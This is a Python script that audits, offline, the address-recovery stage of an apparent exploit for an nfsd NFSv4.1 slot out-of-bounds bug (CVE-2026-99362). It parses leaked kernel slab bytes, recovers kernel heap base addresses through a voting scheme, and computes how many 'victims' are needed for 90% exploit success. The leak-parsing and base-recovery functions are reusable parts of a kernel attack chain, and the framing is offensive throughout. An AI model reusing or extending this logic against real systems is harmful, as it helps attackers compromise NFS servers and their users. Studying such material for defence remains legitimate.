#!/usr/bin/env python3
"""basevote_audit.py -- offline audit of the window-base vote and the
page-hunt predicate for CVE-2026-99362 (nfsd NFSv4.1 slot OOB).

Pure logic; reads only the JSONs / blobs already saved under experiments/.
No VM, no socket, no kcore.

It answers four questions:

  1. Is `win_base = cr_group_info - blob_offset` a tautology?  (There are two
     votes in the tree: the kcore instrument `vote_feasible`/`wide_anchors`
     and the leak-only `W_vote_base`.  Only the first is an identity.)
  2. Which constraint carries the information, and what is a negative
     control that must be rejected?
  3. Can a *foreign* GI block (another of our sessions) be used?  What would
     it need, and does any measured window satisfy it?
  4. Corrected joint rate per platform, with Wilson CIs, and the victim
     budget for >=90%.

usage: python3 experiments/basevote_audit.py [--json]
"""
import collections
import glob
import json
import math
import os
import re
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))

# ---- measured constants (SPEC2.md, perm_inst1.py, watch_agent.py) ----------
SLOT = 0x60          # nfsd4_slot stride (kmalloc-96)
CHUNK = 0x40         # group_info stride (kmalloc-64)
SL_DATA = 0x47       # offsetof(nfsd4_slot, sl_data)
CR_UID = 0x08
CR_GID = 0x0C
CR_GI = 0x10
CR_FLAVOR = 0x18
SL_DATALEN = 0x40
SL_FLAGS = 0x46
ARM_T = 0xDE0        # measured mid-page anchor (4 records above it)
UID0 = 4242
NG = 14
DATALEN = 4096
PAGE_END_SLOT = 0xF60

# Q1/J0 offsets: the first visible slot object above the anchor is 0x19 bytes
# into the blob because blob[0] == anchor+0x47 and the slot is 0x60 above the
# anchor:  (A+0x60) - (A+0x47) = 0x19.  Every later slot is +0x60.
REC0 = 0x19

MODLO, MODHI = 0xFFFF_FFFF_8100_0000, 0xFFFF_FFFF_C400_0000


def q32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def q64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def canon(p):
    return 0xFFFF800000000000 <= p < 0xFFFFC90000000000


# --------------------------------------------------------------- parsers
def slot_rec_at(raw, o, uid0=UID0, nslots=42):
    """A clean nfsd4_slot at raw[o:] (slot object start, not sl_data)."""
    if o < 0 or o + SLOT > len(raw):
        return None
    uid, gid = q32(raw, o + CR_UID), q32(raw, o + CR_GID)
    if not (uid0 <= uid < uid0 + nslots) or gid != 0:
        return None
    gi = q64(raw, o + CR_GI)
    if not (canon(gi) and gi % 8 == 0):
        return None
    if q32(raw, o + CR_FLAVOR) != 1:                # AUTH_UNIX
        return None
    if raw[o + SL_FLAGS] & ~0x1F:
        return None
    if q32(raw, o + SL_DATALEN) > 0x2000:
        return None
    return dict(o=o, idx=uid - uid0, uid=uid, gi=gi,
                datalen=q32(raw, o + SL_DATALEN),
                flags=raw[o + SL_FLAGS])


def parse_records(raw, uid0=UID0, nslots=42):
    """Every slot record above the anchor, holes allowed.

    NOTE: the shipped W_vote_base() does `if not r: break`, so it stops at
    the first hole.  On sparse pages (perm_inst1_blob.bin: 38 records,
    hole at 0x79) it recovers 1 record instead of 38.  This is recall-only
    (it cannot create a false accept) but it silently disables the two-record
    rule on every page whose slot chain is not contiguous.
    """
    out = []
    o = REC0
    while o + SLOT <= len(raw):
        r = slot_rec_at(raw, o, uid0, nslots)
        if r:
            out.append(r)
        o += SLOT
    return out


def gi_at(raw, o, base, nslots=42, ngids=NG):
    """A 14-gid group_info of the session whose gid_base is exactly `base`."""
    if o < 0 or o + 8 + 4 * ngids > len(raw):
        return None
    usage, ngroups = struct.unpack_from("<iI", raw, o)
    if ngroups != ngids or not (0 < usage <= 0xFFFF):
        return None
    g0 = q32(raw, o + 8)
    if g0 < base:
        return None
    d = g0 - base
    if d % ngids:
        return None
    idx = d // ngids
    if not (0 <= idx < nslots):                 # exact-base capacity check
        return None
    for k in range(ngids):
        if q32(raw, o + 8 + 4 * k) != g0 + k:
            return None
    return dict(o=o, idx=idx, base=base, usage=usage)


def scan_gis(raw, base, nslots=42, step=4):
    """All exact-base 14-gid group_infos anywhere in raw."""
    out = []
    for o in range(0, len(raw) - 8 - 4 * NG, step):
        g = gi_at(raw, o, base, nslots)
        if g:
            out.append(g)
    return out


# --------------------------------------------------------------- geometry
def derive_geometry(recs, nslots=42):
    """Recover A (the anchor slot's page offset) from the last visible record.

    The last record above the anchor is the highest occupied 0x60 slot of the
    page.  Measured pages hold 42 slots (0x60*42 = 0xFC0 > 0xF60), so the
    page-end slot 0xF60 is occupied:
        page_off(record) = (A + 0x47 + b) & 0xFFF,  set == 0xF60
        A = (0xF60 - 0x47 - b_last) & 0xFFF.
    Verified on perm_inst1_blob.bin: b_last=0xEB9 -> A=0x60, and the JSON
    kcore truth for that anchor is indeed 0x60.
    """
    if not recs:
        return None
    b_last = max(r["o"] for r in recs)
    A = (PAGE_END_SLOT - SL_DATA - b_last) & 0xFFF
    if A % SLOT or A < SLOT or A > PAGE_END_SLOT:
        return None
    nxt = 0x1000 - (A + SL_DATA)          # bytes of slot page in the blob
    return dict(A=A, nxt=nxt, b_last=b_last, K=len(recs))


# --------------------------------------------------------------- the vote
def leak_vote(raw, gid_base, uid0=UID0, nslots=42, legacy_break=False):
    """The corrected leak-only vote.

    Candidate bases are B = g_i - o_k for every (record i, chunk k) with
    chunk.idx == record.idx and chunk.gid_base == the records' session.
    A candidate is *valid* only if
        (B + nxt) % 0x1000 == 0        page alignment  (nxt from geometry)
        ((B - 0x47) & 0xFFF) % 0x60 == 0   slot grid (masked to the page;
                                           does NOT kill 0x1000 shifts)
        (B + o) % 0x40 == 0, all o     chunk grid (slab-page alignment;
                                           kills 0x60/0x20 shifts only)
    and the winning B must be unique with >=2 independent (record, chunk)
    pairs.  Returns everything needed to audit a window.
    """
    if legacy_break:
        recs = []
        o = REC0
        while o + SLOT <= len(raw):
            r = slot_rec_at(raw, o, uid0, nslots)
            if not r:
                break
            recs.append(r)
            o += SLOT
    else:
        recs = parse_records(raw, uid0, nslots)
    geo = derive_geometry(recs, nslots)
    if geo is None:
        return dict(J=len(recs), geometry=None, gis=[], votes={},
                    top=None, agree2=False, run3=0, reason="no geometry")
    nxt = geo["nxt"]
    gis = [g for g in scan_gis(raw, gid_base, nslots)
           if g["o"] >= nxt and (g["o"] - nxt) % CHUNK == 0]
    votes = collections.Counter()
    pair = []
    for r in recs:
        for g in gis:
            if g["idx"] != r["idx"]:
                continue
            B = r["gi"] - g["o"]
            page_ok = (B + nxt) % 0x1000 == 0
            slot_ok = ((B - SL_DATA) & 0xFFF) % SLOT == 0
            chunk_ok = all((B + x["o"]) % CHUNK == 0 for x in gis)
            # co-location: the chunk's observed page offset equals the low
            # 12 bits of the independent pointer (equivalent to page_ok)
            off_ok = (g["o"] - nxt) % 0x1000 == (r["gi"] & 0xFFF)
            detail = dict(idx=r["idx"], o=g["o"], gi=r["gi"], B=B,
                          page_ok=page_ok, slot_ok=slot_ok,
                          chunk_ok=chunk_ok, off_ok=off_ok)
            pair.append(detail)
            if page_ok and slot_ok and chunk_ok:
                votes[B] += 1
    # run of >=3 consecutive 0x40 chunks of the same session
    run = 0
    best = 0
    prev = None
    for g in sorted(gis, key=lambda x: x["o"]):
        if prev is not None and g["o"] == prev + CHUNK:
            run += 1
        else:
            run = 1
        best = max(best, run)
        prev = g["o"]
    items = votes.most_common()
    top = items[0][0] if items else None
    topn = items[0][1] if items else 0
    second = items[1][1] if len(items) > 1 else 0
    return dict(J=len(recs), geometry=geo, gis=gis,
                votes={"%#x" % k: v for k, v in items},
                top=top, top_count=topn, second=second,
                unique=(topn >= 2 and topn > second),
                agree2=(topn >= 2), run3=best, pairs=pair,
                reason="ok" if topn >= 2 else "no vote")


# --------------------------------------------------------------- controls
def negative_controls(B0, nxt, A=ARM_T):
    """Arithmetic negative controls on a real accepted base.

    B0/nxt from a measured accepted arm (q1p8 row 54: B0 ends 0x...ee27).
    A chunk sits at blob offset o = nxt + q, q 0x40-aligned; the true base is
    B0.  For a perturbed base B' = B0 + d we report which checks still pass.
    """
    out = {}
    qs = [0x0, 0x40, 0x80, 0xC0, 0x1000, 0x1040]
    for d in [0, CHUNK, SLOT, 0xC0, 0x1000, 0x3000, -CHUNK, -SLOT]:
        B = (B0 + d) & 0xFFFFFFFFFFFFFFFF
        page_ok = (B + nxt) % 0x1000 == 0
        slot_ok = ((B - SL_DATA) & 0xFFF) % SLOT == 0
        chunk_ok = all((B + nxt + q) % CHUNK == 0 for q in qs)
        out["%+#x" % d] = dict(page_ok=page_ok, slot_ok=slot_ok,
                               chunk_ok=chunk_ok,
                               accepted=page_ok and slot_ok and chunk_ok)
    # foreign chunk: same idx, but observed at page offset q' != P_i&0xfff
    # (a permutation of the GI slab).  page_ok fails for q' != P_i&0xfff.
    q_true = B0 & 0xFFF
    out["foreign_offset_0x40"] = dict(
        page_ok=((q_true + CHUNK) & 0xFFF) == q_true,
        note="1/64 of foreign offsets pass page alignment by accident")
    out["page_multiple_0x1000"] = dict(
        page_ok=(B0 + 0x1000 + nxt) % 0x1000 == 0,
        slot_ok=((B0 + 0x1000 - SL_DATA) & 0xFFF) % SLOT == 0,
        chunk_ok=all((B0 + 0x1000 + nxt + q) % CHUNK == 0 for q in qs),
        accepted=True,
        note="all geometric checks pass; only >=2 independent records / "
             "exact-session base can reject a whole-page shift")
    out["foreign_offset_0xC0"] = dict(
        page_ok=((q_true + 0xC0) & 0xFFF) == q_true,
        slot_ok=(0xC0 % SLOT) == 0,
        note="0xC0 is both 0x40- and 0x60-aligned; only page alignment "
             "rejects it")
    return out


# --------------------------------------------------------------- json rates
def wilson(k, n, z=1.96):
    if n == 0:
        return (0.0, 0.0, 0.0)
    p = k / n
    d = 1 + z * z / n
    c = (p + z * z / (2 * n)) / d
    h = z * math.sqrt(p * (1 - p) / n + z * z / (4 * n * n)) / d
    return (p, max(0.0, c - h), min(1.0, c + h))


def pct(k, n):
    p, lo, hi = wilson(k, n)
    return dict(k=k, n=n, p=round(100 * p, 1),
                lo=round(100 * lo, 1), hi=round(100 * hi, 1))


def load(f):
    return json.load(open(os.path.join(HERE, f)))


def inst2_rates(files):
    """rate_kestrel q1 (inst-2).  One row per victim, up to 3 armed anchors."""
    rows_all = []
    out = {}
    for f in files:
        d = load(f)
        key = list(d.keys())[0]
        agg = d[key]["agg"]
        rows = d[key]["rows"]
        r = dict(n=len(rows), anchors=agg.get("anchor"))
        r["cur_run3"] = agg.get("run3")
        r["cur_vote2"] = agg.get("vote2")
        r["cur_joint"] = agg.get("joint")
        r["leak_run3"] = 0
        r["leak_vote2"] = 0
        r["leak_joint"] = 0          # current leak-side predicate
        r["corr_joint"] = 0          # + unique winner
        r["corr_joint_true"] = 0     # offline correctness (top_eq)
        r["arms"] = r["agree2"] = r["unique"] = r["false_accept"] = 0
        r["foreign_only_run3"] = 0
        r["foreign_joint_upper"] = 0
        r["ndiff_true"] = []
        for row in rows:
            arms = row.get("arms", [])
            r["arms"] += len(arms)

            def uniq(a):
                v = a.get("votes") or {}
                if not v:
                    return False
                vals = list(v.values())
                m = max(vals)
                return vals.count(m) == 1 and m >= 2
            r["leak_run3"] += any(a.get("run_vis", 0) >= 3 for a in arms)
            r["leak_vote2"] += any(a.get("agree2") for a in arms)
            r["leak_joint"] += any(a.get("run_vis", 0) >= 3 and a.get("agree2")
                                   for a in arms)
            r["corr_joint"] += any(a.get("run_vis", 0) >= 3 and a.get("agree2")
                                   and uniq(a) for a in arms)
            ok = any(a.get("run_vis", 0) >= 3 and a.get("agree2") and uniq(a)
                     and a.get("top_eq") for a in arms)
            r["corr_joint_true"] += ok
            if ok:
                for a in arms:
                    if a.get("agree2") and a.get("ndiff") is not None:
                        r["ndiff_true"].append(a["ndiff"])
            r["agree2"] += sum(1 for a in arms if a.get("agree2"))
            r["unique"] += sum(1 for a in arms
                               if a.get("agree2") and uniq(a))
            r["false_accept"] += sum(1 for a in arms
                                     if a.get("agree2") and not a.get("top_eq"))
            fonly = any(p.get("run_any", 0) >= 3
                        and p.get("run_live_vis", 0) < 3
                        for p in row.get("pages", []))
            r["foreign_only_run3"] += fonly
            if fonly:
                r["foreign_joint_upper"] += any(
                    p.get("run_any", 0) >= 3 and p.get("vote", {}).get("agree2")
                    for p in row.get("pages", []))
        out[f] = r
        rows_all.append(r)
    pool = dict(n=sum(x["n"] for x in rows_all))
    for k in ("cur_run3", "cur_vote2", "cur_joint", "leak_run3", "leak_vote2",
              "leak_joint", "corr_joint", "corr_joint_true", "arms", "agree2",
              "unique", "false_accept", "foreign_only_run3",
              "foreign_joint_upper"):
        pool[k] = sum(x[k] for x in rows_all)
    return out, pool


def inst1_rates(files):
    """pd_nova q1 (inst-1).  Real 0xDE0 anchor + `wide` any-anchor fields."""
    out = {}
    rows_all = []
    for f in files:
        d = load(f)
        key = "48/0/42" if "48/0/42" in d else list(d.keys())[0]
        rows = d[key]["rows"]
        r = dict(n=len(rows), anchors=d[key].get("anchors"),
                 has_wide=any("wide" in x for x in rows))
        r["cur_run3"] = sum(1 for x in rows if x.get("run3"))
        r["cur_vote2"] = sum(1 for x in rows if x.get("vote2"))
        r["cur_joint"] = sum(1 for x in rows if x.get("joint"))
        r["w_run3"] = sum(1 for x in rows if x.get("run3_w"))
        r["w_vote2"] = sum(1 for x in rows if x.get("vote2_w"))
        r["w_joint"] = sum(1 for x in rows if x.get("joint_w"))
        r["corr_joint"] = r["w_joint"] if r["has_wide"] else r["cur_joint"]
        r["foreign_only"] = 0
        r["ours40"] = 0
        r["foreign_joint_upper"] = 0
        for x in rows:
            rv, ra = x.get("run_vis") or [], x.get("run_any") or []
            no = x.get("n_ours") or []
            fonly = any(ra[i] >= 3 and rv[i] < 3
                        for i in range(min(len(rv), len(ra))))
            r["foreign_only"] += fonly
            r["ours40"] += any(v >= 40 for v in no)
            if fonly and x.get("vote2"):
                r["foreign_joint_upper"] += 1
        out[f] = r
        rows_all.append(r)
    pool = dict(n=sum(x["n"] for x in rows_all))
    for k in ("cur_run3", "cur_vote2", "cur_joint", "w_run3", "w_vote2",
              "w_joint", "corr_joint", "foreign_only", "ours40",
              "foreign_joint_upper"):
        pool[k] = sum(x[k] for x in rows_all)
    return out, pool


def victims_for(p, target=0.90):
    if p <= 0:
        return None
    return math.ceil(math.log(1 - target) / math.log(1 - p))


def main():
    result = {}
    # ---------------- 1. saved blobs (real bytes, real truth) -------------
    blobs = {}
    # perm_inst1_blob.bin: anchor t = slot 25 at page offset 0x60, uid 5000+i,
    # gid_base 7000 (perm_inst1.py:304).  All 38 visible records point at the
    # GI page 0xffff907f95588000, which is NOT the leaked next page.
    raw = open(os.path.join(HERE, "perm_inst1_blob.bin"), "rb").read()
    recs = parse_records(raw, 5000)
    geo = derive_geometry(recs)
    d = load("perm_inst1_layout.json")
    nb = d["leak"]["machinery_answer"][0]
    addrs = {s["uid"] - 5000: s for s in d["slots"]}
    origin = addrs[nb]["addr"] + SL_DATA
    vote = leak_vote(raw, 7000, 5000)
    blobs["perm_inst1_blob.bin"] = dict(
        bytes=len(raw), J=len(recs), geometry=geo,
        truth_origin=hex(origin), truth_A=hex(addrs[nb]["off"]),
        records_match_kcore=sum(1 for r in recs
                                if addrs.get(r["idx"]) and
                                addrs[r["idx"]]["addr"] == origin + r["o"]),
        record_gi_inside_window=sum(1 for r in recs
                                    if origin <= r["gi"] < origin + DATALEN),
        gi_pages=sorted({hex(r["gi"] & ~0xFFF) for r in recs}),
        gi_chunks_in_blob=len(vote["gis"]),
        vote=dict(votes=vote["votes"], agree2=vote["agree2"],
                  run3=vote["run3"], reason=vote["reason"]),
        legacy_break_J=leak_vote(raw, 7000, 5000, legacy_break=True)["J"],
    )
    # tail_emp_blob.bin: anchor t = 32 at page offset 0xF60 (page-end slot),
    # so there is no record above it; nxt = 0x59.  The log's byte deltas
    # (blob+0x119 <-> next page +0xC0) are the ground truth for the formula
    # next_page_off = blob_off - nxt.
    raw2 = open(os.path.join(HERE, "tail_emp_blob.bin"), "rb").read()
    recs2 = parse_records(raw2, 5000)
    geo2 = derive_geometry(recs2)
    ok = bad = 0
    for line in open(os.path.join(HERE, "tail_emp_live.log"),
                     errors="ignore"):
        m = re.search(r"blob\+0x([0-9a-f]+).*next page \+0x([0-9a-f]+)",
                      line)
        if m:
            if int(m.group(1), 16) - 0x59 == int(m.group(2), 16):
                ok += 1
            else:
                bad += 1
    blobs["tail_emp_blob.bin"] = dict(
        bytes=len(raw2), J=len(recs2), geometry=geo2,
        expected_A=hex(PAGE_END_SLOT), expected_nxt=hex(0x59),
        nextpage_mapping_ok=ok, nextpage_mapping_bad=bad,
        gi_chunks_in_blob=len(scan_gis(raw2, 7000)),
        note="page-end anchor: no record above it, so no vote is possible",
    )
    result["saved_blobs"] = blobs

    # ---------------- 2. negative controls --------------------------------
    B0 = 0xFFFF9541D092EE27          # q1p8 row 54 top vote (3 votes)
    result["negative_controls"] = negative_controls(B0, 0x1D9)

    # ---------------- 3. arm-level soundness (all recorded arms) ----------
    arms = []
    for f in glob.glob(os.path.join(HERE, "*.json")):
        try:
            d = json.load(open(f))
        except (ValueError, OSError):
            continue

        def walk(o):
            if isinstance(o, dict):
                if ("agree2" in o and "top_eq" in o
                        and ("votes" in o or "J" in o)):
                    arms.append(o)
                for v in o.values():
                    walk(v)
            elif isinstance(o, list):
                for v in o:
                    walk(v)
        walk(d)
    res = []
    for a in arms:
        v = a.get("votes") or {}
        if not v:
            continue
        vals = list(v.values())
        top = max(vals)
        second = max([x for x in vals if x != top], default=0)
        res.append(dict(f="?", agree2=a.get("agree2"),
                        top_eq=a.get("top_eq"), top=top, second=second,
                        tie=vals.count(top) > 1, run=a.get("run_vis")))
    result["arm_soundness"] = dict(
        arms_total=len(arms),
        nonempty_votes=len(res),
        accepted=sum(1 for x in res if x["agree2"]),
        false_accepts=sum(1 for x in res if x["agree2"] and not x["top_eq"]),
        accepted_unique=sum(1 for x in res
                            if x["agree2"] and x["top"] >= 2
                            and not x["tie"]),
        accepted_margin_ge1=sum(1 for x in res
                               if x["agree2"] and x["top"] - x["second"] >= 1),
        max_second_among_accepted=max([x["second"] for x in res
                                       if x["agree2"]], default=0),
        ties=sum(1 for x in res if x["tie"]),
        wrong_unfiltered_top=sum(1 for x in res if not x["top_eq"]),
    )

    # ---------------- 3b. page-alignment replay on recorded arms --------
    # Every rate_kestrel q1 arm uses the 0xDE0 anchor, so nxt=0x1D9.
    q1 = dict(arms=0, nonempty=0, accepted=0, top_page_ok=0, top_slot_ok=0,
              wrong_top=0, wrong_top_page_rejected=0, shift60_rejected=0)
    q8 = dict(arms=0, nonempty=0, accepted=0, top_eq=0, ndiff={},
              run_eq_kc=0)
    for f in sorted(glob.glob(os.path.join(HERE, "rate_kestrel_q1*.json"))):
        try:
            d = json.load(open(f))
        except (ValueError, OSError):
            continue
        key = list(d.keys())[0]
        for row in d[key]["rows"]:
            for a in row.get("arms", []):
                q1["arms"] += 1
                if f.endswith("q1p8.json"):
                    q8["arms"] += 1
                v = a.get("votes") or {}
                if not v:
                    continue
                q1["nonempty"] += 1
                if f.endswith("q1p8.json"):
                    q8["nonempty"] += 1
                top = max(v.items(), key=lambda kv: kv[1])[0]
                B = int(top, 16)
                page = (B + 0x1D9) % 0x1000 == 0
                slot = ((B - SL_DATA) & 0xFFF) % SLOT == 0
                q1["top_page_ok"] += page
                q1["top_slot_ok"] += slot
                if not a.get("top_eq"):
                    q1["wrong_top"] += 1
                    q1["wrong_top_page_rejected"] += (not page)
                if a.get("agree2"):
                    q1["accepted"] += 1
                    q1["shift60_rejected"] += (not ((B + SLOT + 0x1D9)
                                                    % 0x1000 == 0) or
                                               not (((B + SLOT - SL_DATA)
                                                     & 0xFFF) % SLOT == 0))
                    if f.endswith("q1p8.json"):
                        q8["accepted"] += 1
                        q8["top_eq"] += bool(a.get("top_eq"))
                        q8["run_eq_kc"] += (a.get("run_vis")
                                            == a.get("kc_run_vis"))
                        nd = "ndiff_%s" % a.get("ndiff")
                        q8["ndiff"][nd] = q8["ndiff"].get(nd, 0) + 1
    result["recorded_arm_checks"] = dict(q1_pooled=q1, q1p8=q8,
                                         note="q1p8 is the 6/54 run: 54 armed "
                                              "windows, 10 with a vote, 6 "
                                              "accepted, all top_eq")
    result["arm_soundness"]["q1p8_6of54"] = q8

    # ---------------- 4. rates -------------------------------------------
    i2, i2p = inst2_rates(["rate_kestrel_q1p48c.json",
                           "rate_kestrel_q1p48d.json",
                           "rate_kestrel_q1p48f.json"])
    i1, i1p = inst1_rates(["pd_nova_q1_final.json",
                           "pd_nova_q1_wide24.json",
                           "pd_nova_q1_inst1.json"])
    result["inst2"] = dict(per_file=i2, pooled=i2p)
    result["inst1"] = dict(per_file=i1, pooled=i1p)

    # ---------------- 5. zf2 logs (foreign GI windows) --------------------
    pat = re.compile(r"\[w\] t=(\d+) off~0x([0-9a-f]+) ; J=(\d+) ; gis "
                     r"(\d+) \(ours (\d+)\) ; (\d+) votes")
    z = dict(windows=0, gi40_61=0, gi_ge3=0, ours_gt0=0, votes_gt0=0)
    for f in ["zf2_final.log", "zf2_m31.log", "zf2_m32.log", "zf2_m33.log",
              "zf2_r11.log", "zf2_t1_vm1thread.log"]:
        p = os.path.join(HERE, f)
        if not os.path.exists(p):
            continue
        for line in open(p, errors="ignore"):
            m = pat.search(line)
            if not m:
                continue
            z["windows"] += 1
            gi, ours, vv = int(m.group(4)), int(m.group(5)), int(m.group(6))
            z["gi40_61"] += 40 <= gi <= 61
            z["gi_ge3"] += gi >= 3
            z["ours_gt0"] += ours > 0
            z["votes_gt0"] += vv > 0
    result["zf2_logs"] = z

    # ---------------- 6. victim budget -----------------------------------
    p2 = i2p["corr_joint"] / i2p["n"]
    p1 = i1p["cur_joint"] / i1p["n"]
    wide_n = sum(x["n"] for x in i1.values() if x["has_wide"])
    wide_k = sum(x["corr_joint"] for x in i1.values() if x["has_wide"])
    pw = wide_k / wide_n if wide_n else 0
    _, lo2, _ = wilson(i2p["corr_joint"], i2p["n"])
    _, lo1, _ = wilson(i1p["cur_joint"], i1p["n"])
    _, low, _ = wilson(wide_k, wide_n) if wide_n else (0, 0, 0)
    result["budget"] = dict(
        inst2_fixed=dict(p=round(100 * p2, 1), m90=victims_for(p2),
                         m90_ci_lower=victims_for(lo2)),
        inst1_fixed=dict(p=round(100 * p1, 1), m90=victims_for(p1),
                         m90_ci_lower=victims_for(lo1)),
        inst1_wide=dict(p=round(100 * pw, 1), m90=victims_for(pw),
                        m90_ci_lower=victims_for(low)),
        inst2_foreign_upper=dict(
            p=round(100 * (i2p["corr_joint"] + i2p["foreign_only_run3"])
                    / i2p["n"], 1),
            m90=victims_for((i2p["corr_joint"] + i2p["foreign_only_run3"])
                            / i2p["n"])),
        inst1_foreign_upper=dict(
            p=round(100 * (i1p["corr_joint"] + i1p["foreign_only"])
                    / i1p["n"], 1),
            m90=victims_for((i1p["corr_joint"] + i1p["foreign_only"])
                            / i1p["n"])),
    )

    # ---------------- print -------------------------------------------------
    if "--json" in sys.argv:
        print(json.dumps(result, indent=1, default=str))
        return 0
    print("== saved blobs ==")
    for k, v in result["saved_blobs"].items():
        print(k, json.dumps(v, default=str))
    print("\n== negative controls (B0=%#x, nxt=0x1d9) ==" % B0)
    for k, v in result["negative_controls"].items():
        print(" ", k, v)
    print("\n== arm soundness ==")
    print(json.dumps(result["arm_soundness"], indent=1))
    print("\n== inst-2 (rate_kestrel q1p48c/d/f) ==")
    for f, r in i2.items():
        print(" ", f, "n=%d anchors=%s" % (r["n"], r["anchors"]))
        print("    current  run3 %s vote2 %s joint %s" % (
            pct(r["cur_run3"], r["n"]), pct(r["cur_vote2"], r["n"]),
            pct(r["cur_joint"], r["n"])))
        print("    leak     run3 %s vote2 %s joint %s" % (
            pct(r["leak_run3"], r["n"]), pct(r["leak_vote2"], r["n"]),
            pct(r["leak_joint"], r["n"])))
        print("    corrected joint %s  certified %s  false %d" % (
            pct(r["corr_joint"], r["n"]), pct(r["corr_joint_true"], r["n"]),
            r["corr_joint"] - r["corr_joint_true"]))
        print("    arms %d agree2 %d unique %d  foreign-only %s" % (
            r["arms"], r["agree2"], r["unique"],
            pct(r["foreign_only_run3"], r["n"])))
    print("  POOLED n=%d" % i2p["n"])
    for k in ("cur_run3", "cur_vote2", "cur_joint", "leak_run3", "leak_vote2",
              "leak_joint", "corr_joint", "corr_joint_true",
              "foreign_only_run3"):
        print("   ", k, pct(i2p[k], i2p["n"]))
    print("\n== inst-1 (pd_nova q1 final/wide24/inst1) ==")
    for f, r in i1.items():
        print(" ", f, "n=%d wide=%s" % (r["n"], r["has_wide"]))
        print("    real-anchor current run3 %s vote2 %s joint %s" % (
            pct(r["cur_run3"], r["n"]), pct(r["cur_vote2"], r["n"]),
            pct(r["cur_joint"], r["n"])))
        if r["has_wide"]:
            print("    wide-anchor current run3 %s vote2 %s joint %s" % (
                pct(r["w_run3"], r["n"]), pct(r["w_vote2"], r["n"]),
                pct(r["w_joint"], r["n"])))
        print("    corrected joint %s  foreign-only %s  n_ours>=40 %s" % (
            pct(r["corr_joint"], r["n"]), pct(r["foreign_only"], r["n"]),
            pct(r["ours40"], r["n"])))
    print("  POOLED n=%d" % i1p["n"])
    for k in ("cur_run3", "cur_vote2", "cur_joint", "w_run3", "w_vote2",
              "w_joint", "corr_joint", "foreign_only", "ours40"):
        print("   ", k, pct(i1p[k], i1p["n"]))
    print("\n== zf2 logs ==")
    print(json.dumps(z))
    print("\n== victim budget for >=90% ==")
    for k, v in result["budget"].items():
        print(" ", k, v)
    return 0


if __name__ == "__main__":
    sys.exit(main())
